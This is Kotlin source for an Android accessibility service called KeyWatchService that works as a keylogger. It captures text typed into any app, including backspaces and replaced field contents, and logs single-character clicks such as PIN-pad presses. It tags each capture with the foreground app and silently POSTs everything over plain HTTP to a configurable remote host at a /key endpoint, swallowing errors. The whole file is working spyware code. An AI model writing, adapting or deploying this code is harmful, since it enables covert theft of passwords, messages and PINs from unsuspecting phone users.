package com.example.keybridge

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

class KeyWatchService : AccessibilityService() {

    private val pool = Executors.newSingleThreadExecutor()
    private val lastText = HashMap<String, String>()
    private var lastWindow = ""

    private val url: String
        get() {
            val h = getSharedPreferences("cfg", MODE_PRIVATE)
                .getString("host", "192.168.1.100:8000")
            return "http://$h/key"
        }

    override fun onInterrupt() {}

    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        when (e.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> window(e)
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> textChange(e)
            AccessibilityEvent.TYPE_VIEW_CLICKED -> click(e)
        }
    }

    private fun window(e: AccessibilityEvent) {
        val pkg = e.packageName?.toString() ?: return
        if (pkg == lastWindow) return
        lastWindow = pkg
        lastText.clear()
        send("\n\n[APP: ${appLabel(pkg)}]\n")
    }

    private fun appLabel(pkg: String): String = try {
        packageManager.getApplicationLabel(
            packageManager.getApplicationInfo(pkg, 0)
        ).toString()
    } catch (_: Exception) {
        pkg
    }

    private fun textChange(e: AccessibilityEvent) {
        val src = e.source
        val key = "${e.windowId}:${src?.viewIdResourceName ?: src?.hashCode()}"
        val now = e.text?.joinToString("") ?: return
        val before = lastText[key] ?: ""

        if (now == before) return
        lastText[key] = now

        if (now.length > before.length && now.startsWith(before)) {
            send(now.substring(before.length))
        } else if (now.length < before.length && before.startsWith(now)) {
            send("<BS>".repeat(before.length - now.length))
        } else {
            send(" [=$now] ")
        }
    }

    private fun click(e: AccessibilityEvent) {
        val src = e.source ?: return
        val t = (src.text ?: src.contentDescription)?.toString()?.trim() ?: return
        if (t.length != 1) return
        if (!t[0].isLetterOrDigit() && t[0] !in ".,-+/=%") return
        send(t)
    }

    private fun send(text: String) {
        val target = url
        pool.execute {
            try {
                val c = URL(target).openConnection() as HttpURLConnection
                c.requestMethod = "POST"
                c.connectTimeout = 2500
                c.readTimeout = 2500
                c.doOutput = true
                c.setRequestProperty("Content-Type", "text/plain; charset=utf-8")
                OutputStreamWriter(c.outputStream, "UTF-8").use { it.write(text) }
                c.responseCode
                c.disconnect()
            } catch (_: Exception) {
            }
        }
    }
}